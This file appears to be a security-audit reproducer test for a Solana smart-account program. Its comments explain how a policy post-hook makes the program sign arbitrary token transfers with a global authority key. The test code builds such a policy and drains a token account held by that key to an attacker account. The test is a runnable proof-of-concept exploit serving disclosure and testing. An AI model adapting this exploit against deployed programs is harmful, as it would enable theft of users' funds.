import * as smartAccount from "@sqds/smart-account";
import * as web3 from "@solana/web3.js";
import assert from "assert";
import {
  createAutonomousMultisig,
  createLocalhostConnection,
  generateSmartAccountSigners,
  getTestProgramId,
  TestMembers,
} from "../../utils";
import { PublicKey, TransactionInstruction } from "@solana/web3.js";
import { getSmartAccountPda, utils } from "@sqds/smart-account";
import {
  createMint,
  getOrCreateAssociatedTokenAccount,
  mintTo,
  getAccount,
  TOKEN_PROGRAM_ID,
} from "@solana/spl-token";

const programId = getTestProgramId();
const connection = createLocalhostConnection();
const NOOP_PROGRAM = new PublicKey(
  "noopb9bkMVfRPU8AsbpTUg8AQkHtKwMYZiFUjNRtMmV"
);

// --- AUDIT REPRODUCER (Finding A: ProgramInteraction policy hook signs an
// arbitrary CPI as the global HOOK_AUTHORITY) ---
//
// Hook::execute (program_interaction.rs:408-481) takes the hook's program_id
// and instruction_data verbatim from the policy, force-marks HOOK_AUTHORITY as
// a (readonly) signer, and invoke_signed's with seeds [SEED_HOOK_AUTHORITY] —
// a GLOBAL seed shared by every smart account. Because
// HOOK_AUTHORITY_PUBKEY == create_program_address([SEED_HOOK_AUTHORITY], crate::ID)
// (seeds.rs:79), that signature is valid: the program will sign ANY instruction
// the policy author chooses as HOOK_AUTHORITY. The guard error
// `ProgramInteractionHookAuthorityCannotBePartOfHookAccounts` is dead (never
// referenced), so nothing stops HOOK_AUTHORITY from being a hook account.
//
// This drives the live program: a token account OWNED BY HOOK_AUTHORITY is
// emptied to an attacker by a policy whose post-hook is an SPL Token transfer
// (authority = HOOK_AUTHORITY signs readonly, source token account writable).
describe("Flow / Finding A - hook signs arbitrary CPI as HOOK_AUTHORITY", () => {
  let members: TestMembers;

  before(async () => {
    members = await generateSmartAccountSigners(connection);
  });

  it("a policy hook drains a token account controlled by HOOK_AUTHORITY", async () => {
    // The global hook authority PDA on the (testing) program id. Off-curve,
    // derived with no bump from the global seed.
    const hookAuthority = PublicKey.createProgramAddressSync(
      [Buffer.from("hook_authority_seeds_test")],
      programId
    );
    assert.strictEqual(
      hookAuthority.toBase58(),
      "3DBe6CrgCNQ3ydaTRX8j3WenQRdQxkhj87Hqe2MAwwHx",
      "derived HOOK_AUTHORITY must match the on-chain constant"
    );

    // Attacker-controlled recipient.
    const attacker = web3.Keypair.generate();

    // --- A token account that HOOK_AUTHORITY controls, holding 1000 tokens ---
    const mint = await createMint(
      connection,
      members.voter,
      members.voter.publicKey,
      null,
      6
    );
    const victimTokenAccount = (
      await getOrCreateAssociatedTokenAccount(
        connection,
        members.voter,
        mint,
        hookAuthority,
        true // allowOwnerOffCurve — HOOK_AUTHORITY is a PDA
      )
    ).address;
    const attackerTokenAccount = (
      await getOrCreateAssociatedTokenAccount(
        connection,
        members.voter,
        mint,
        attacker.publicKey
      )
    ).address;
    await mintTo(
      connection,
      members.voter,
      mint,
      victimTokenAccount,
      members.voter,
      1_000_000_000
    );

    // --- A normal multisig + a ProgramInteraction policy carrying the hook ---
    const settingsPda = (
      await createAutonomousMultisig({
        connection,
        members,
        threshold: 1,
        timeLock: 0,
        programId,
      })
    )[0];
    const policySeed = 1;
    const [sourceSmartAccountPda] = await getSmartAccountPda({
      settingsPda,
      accountIndex: 0,
      programId,
    });
    const [policyPda] = smartAccount.getPolicyPda({
      settingsPda,
      policySeed,
      programId,
    });

    const DRAIN_AMOUNT = 750_000_000;
    // SPL Token legacy Transfer: discriminator 3, then u64 amount (LE).
    const transferData = Buffer.alloc(9);
    transferData.writeUInt8(3, 0);
    transferData.writeBigUInt64LE(BigInt(DRAIN_AMOUNT), 1);

    const policyCreationPayload: smartAccount.generated.PolicyCreationPayload = {
      __kind: "ProgramInteraction",
      fields: [
        {
          accountIndex: 0,
          instructionsConstraints: [],
          preHook: null,
          // The attacker-chosen CPI the program will sign as HOOK_AUTHORITY.
          postHook: {
            numExtraAccounts: 3, // [source, dest, authority]
            accountConstraints: [],
            instructionData: new Uint8Array(transferData),
            programId: TOKEN_PROGRAM_ID,
            passInnerInstructions: false,
          },
          spendingLimits: [],
        },
      ],
    };

    let signature = await smartAccount.rpc.createSettingsTransaction({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(1),
      creator: members.proposer.publicKey,
      actions: [
        {
          __kind: "PolicyCreate",
          seed: policySeed,
          policyCreationPayload,
          signers: [{ key: members.voter.publicKey, permissions: { mask: 7 } }],
          threshold: 1,
          timeLock: 0,
          startTimestamp: null,
          expirationArgs: null,
        },
      ],
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.createProposal({
      connection,
      feePayer: members.proposer,
      settingsPda,
      transactionIndex: BigInt(1),
      creator: members.proposer,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.approveProposal({
      connection,
      feePayer: members.voter,
      settingsPda,
      transactionIndex: BigInt(1),
      signer: members.voter,
      programId,
    });
    await connection.confirmTransaction(signature);
    signature = await smartAccount.rpc.executeSettingsTransaction({
      connection,
      feePayer: members.almighty,
      settingsPda,
      transactionIndex: BigInt(1),
      signer: members.almighty,
      rentPayer: members.almighty,
      policies: [policyPda],
      sendOptions: { skipPreflight: true },
      programId,
    });
    await connection.confirmTransaction(signature);

    // --- Build the sync execution payload (a trivial noop main instruction;
    // the hook is what does the work). The WithHooks compiler lays accounts out
    // as [members][preHook][postHook][main], which the program slices back via
    // num_signers + parse_hook_accounts. ---
    // The main instruction must carry a writable signer for the inner-message
    // compiler; the vault is that signer (the program signs it via seeds, then
    // the compiler demotes it to non-signer as for any normal vault tx).
    const mainIx = new TransactionInstruction({
      programId: NOOP_PROGRAM,
      keys: [{ pubkey: sourceSmartAccountPda, isSigner: true, isWritable: true }],
      data: Buffer.alloc(0),
    });
    // Hook::num_accounts() == num_extra_accounts + 1, where the +1 is the target
    // program itself (it must be present in invoke_signed's account_infos). So:
    // 3 transfer accounts [source, dest, authority] + the Token program.
    const postHookAccounts = [
      { pubkey: victimTokenAccount, isWritable: true, isSigner: false },
      { pubkey: attackerTokenAccount, isWritable: true, isSigner: false },
      { pubkey: hookAuthority, isWritable: false, isSigner: false },
      { pubkey: TOKEN_PROGRAM_ID, isWritable: false, isSigner: false },
    ];
    const { instructions, accounts } =
      utils.instructionsToSynchronousTransactionDetailsV2WithHooks({
        vaultPda: sourceSmartAccountPda,
        members: [members.voter.publicKey],
        preHookAccounts: [],
        postHookAccounts,
        transaction_instructions: [mainIx],
      });

    const policyPayload: smartAccount.generated.PolicyPayload = {
      __kind: "ProgramInteraction",
      fields: [
        {
          instructionConstraintIndices: null,
          transactionPayload: {
            __kind: "SyncTransaction",
            fields: [{ accountIndex: 0, instructions }],
          },
        },
      ],
    };

    const victimBefore = (await getAccount(connection, victimTokenAccount))
      .amount;
    const attackerBefore = (await getAccount(connection, attackerTokenAccount))
      .amount;

    let drainError: any = null;
    try {
      signature = await smartAccount.rpc.executePolicyPayloadSync({
        connection,
        feePayer: members.voter,
        policy: policyPda,
        accountIndex: 0,
        numSigners: 1,
        signers: [members.voter],
        policyPayload,
        instruction_accounts: accounts,
        programId,
      });
      await connection.confirmTransaction(signature);
    } catch (e) {
      drainError = e;
      try {
        const logs = (e as any).logs ?? (await (e as any).getLogs?.(connection));
        console.log("Finding A — program logs:\n" + (logs || []).join("\n"));
      } catch (_) {}
    }

    const victimAfter = (await getAccount(connection, victimTokenAccount))
      .amount;
    const attackerAfter = (await getAccount(connection, attackerTokenAccount))
      .amount;

    console.log("Finding A — drain error (if any):", drainError?.toString?.());
    console.log(
      "Finding A — victim TA:",
      victimBefore.toString(),
      "->",
      victimAfter.toString()
    );
    console.log(
      "Finding A — attacker TA:",
      attackerBefore.toString(),
      "->",
      attackerAfter.toString()
    );

    assert.strictEqual(
      attackerAfter - attackerBefore,
      BigInt(DRAIN_AMOUNT),
      "Finding A reproduced: a ProgramInteraction policy hook made the program sign an " +
        "arbitrary SPL Token transfer as HOOK_AUTHORITY, draining a token account HOOK_AUTHORITY " +
        "controls to an attacker — no owner/authority signature, global hook_authority_seeds seed " +
        "(program_interaction.rs:408-481). If this fails with a drain error above, inspect it."
    );
    assert.strictEqual(
      victimBefore - victimAfter,
      BigInt(DRAIN_AMOUNT),
      "victim token account should be debited by the drained amount"
    );
  });
});
